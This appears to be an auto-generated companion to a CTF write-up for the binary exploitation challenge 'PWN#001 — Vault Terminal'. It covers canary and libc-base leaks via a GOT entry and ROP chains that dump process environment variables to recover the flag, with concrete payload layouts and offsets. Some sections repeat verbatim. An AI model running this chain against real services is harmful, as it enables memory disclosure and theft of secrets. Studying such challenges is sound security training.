# PWN#001 — Vault Terminal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-36888D4C8D8048AC`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/pwn/pwn001.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/pwn/pwn001.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

The title/objective ("get a shell") is a deliberate misdirection: seccomp makes the shell impossible, so the player must recognise that a read/write oracle is enough and turn to memory disclosure. This teaches the modern-CTF reality that system/execve are often denied and "flag = file" is an assumption. Putting the flag in the environment (injected via socat/docker FLAG=...) makes the environ dump the natural solve and rewards understanding of libc_start_main's stack layout (argc/argv/envp/auxv). Shipping libc + ld but *not* the matching main binary (remote is recompiled/shifted) forces real remote fingerprinting (GOT-slot identification by leak content, PLT scan) instead of "plug offsets and go".

## Concept

The title/objective ("get a shell") is a deliberate misdirection: seccomp makes the shell impossible, so the player must recognise that a read/write oracle is enough and turn to memory disclosure. This teaches the modern-CTF reality that system/execve are often denied and "flag = file" is an assumption. Putting the flag in the environment (injected via socat/docker FLAG=...) makes the environ dump the natural solve and rewards understanding of libc_start_main's stack layout (argc/argv/envp/auxv). Shipping libc + ld but *not* the matching main binary (remote is recompiled/shifted) forces real remote fingerprinting (GOT-slot identification by leak content, PLT scan) instead of "plug offsets and go".

## Objective

Reproduce the documented solution for PWN#001 — Vault Terminal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Leaking libc base
- 5. The working exploit (full chain)
- 5. The working exploit (full chain) (command 2)
- 5. The working exploit (full chain) (command 3)

## Tools

socat, python, file, docker

## Phases

### analysis: 2. Leaking libc base

0x403fc8 (remote) is stack_chk_fail@GOT, not read@GOT — verified by leaking it and puts()-ing the resolved pointer: it prints 48 85 ff 74 0b e9 46 fb ff ff, the exact system prologue (test rdi,rdi; je; jmp swapcontext+0x110). Therefore: Sanity check that must hold before doing anything else: puts(libc_base) prints \x7fELF\x02\x01\x01\x03 (e_ident + EI_ABIVERSION=3). If it doesn't, the base is wrong. Stage-1 payload (name read, 73 bytes): puts stops at the NUL of the canary's first byte → we read

Documented artifact:
libc_base = leak(0x403fc8) - 0x1202b0     # __stack_chk_fail offset in the provided libc

**Expected:** [72×'B'][canary(8)][saved rbp(8)][G][__stack_chk_fail@GOT=0x403fc8][puts@plt=0x401040][LOOP]

### exploitation: 5. The working exploit (full chain)

All in a single second-cycle payload (multi-stage read + consecutive write syscalls do work; the earlier crashes were the broken pop rsi/pop rdx, not the concept). Result (excerpt of the dump): Minimal Python (stdlib only, socket + struct) — see exploit_final.py (in the challenge working dir) for the runnable version. Skeleton:

Documented artifact:
# cycle 1 : leak libc
name(73)  = 72*'B' + canary + rbp + p64(G) + p64(0x403fc8) + p64(0x401040) + p64(LOOP)
            -> parse 7 bytes -> libc_base = leak - 0x1202b0
            -> assert puts(libc_base) == b"\x7fELF\x02\x01\x01\x03"

# cycle 2 : dump environ
name(73)  = 72*'M' + canary + 8*'K'
payload   = p64(pop_rdi) + p64(libc_base + 0x1eee28) + p64(puts@plt) + p64(LOOP)   # puts(environ)
            -> envptr = unmangled 6 bytes (stack pointer, e.g. 0x7ffd...)

# cycle 3 : walk the environ pointer table
name(73)  = 72*'Z' + canary + 8*'K'
payload   = p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(envptr)
          + p64(pop_rdx) + p64(512)
          + p64(pop_rax) + p64(1) + p64(syscall) + p64(LOOP)      # write(1, envptr, 512)
            -> table of QWORD pointers (0x7f.. / 0x7ffd..)
            -> for each qword ptr :
                 write(1, ptr, 160) -> "KEY=VALUE"

### exploitation: 5. The working exploit (full chain) (command 2)

All in a single second-cycle payload (multi-stage read + consecutive write syscalls do work; the earlier crashes were the broken pop rsi/pop rdx, not the concept). Result (excerpt of the dump): Minimal Python (stdlib only, socket + struct) — see exploit_final.py (in the challenge working dir) for the runnable version. Skeleton:

Documented artifact:
HOSTNAME=6e642d5b60e9
HOME=/nonexistent
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
PWD=<REDACTED_SECRET>
FLAG=<REDACTED_FLAG>      <-- flag
SOCAT_PID=232185
SOCAT_VERSION={target_ip}

### exploitation: 5. The working exploit (full chain) (command 3)

All in a single second-cycle payload (multi-stage read + consecutive write syscalls do work; the earlier crashes were the broken pop rsi/pop rdx, not the concept). Result (excerpt of the dump): Minimal Python (stdlib only, socket + struct) — see exploit_final.py (in the challenge working dir) for the runnable version. Skeleton:

```python
# stage1: leak -> base ; assert puts(base)==b"\x7fELF\x02\x01\x01\x03"
# stage2: puts(environ) -> envptr
# stage3: write(1, envptr, 512) -> pointer table
#         then write(1, ptr, 160) per entry -> "FLAG=<REDACTED_FLAG>"
```

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/pwn/pwn001.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/pwn/pwn001.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
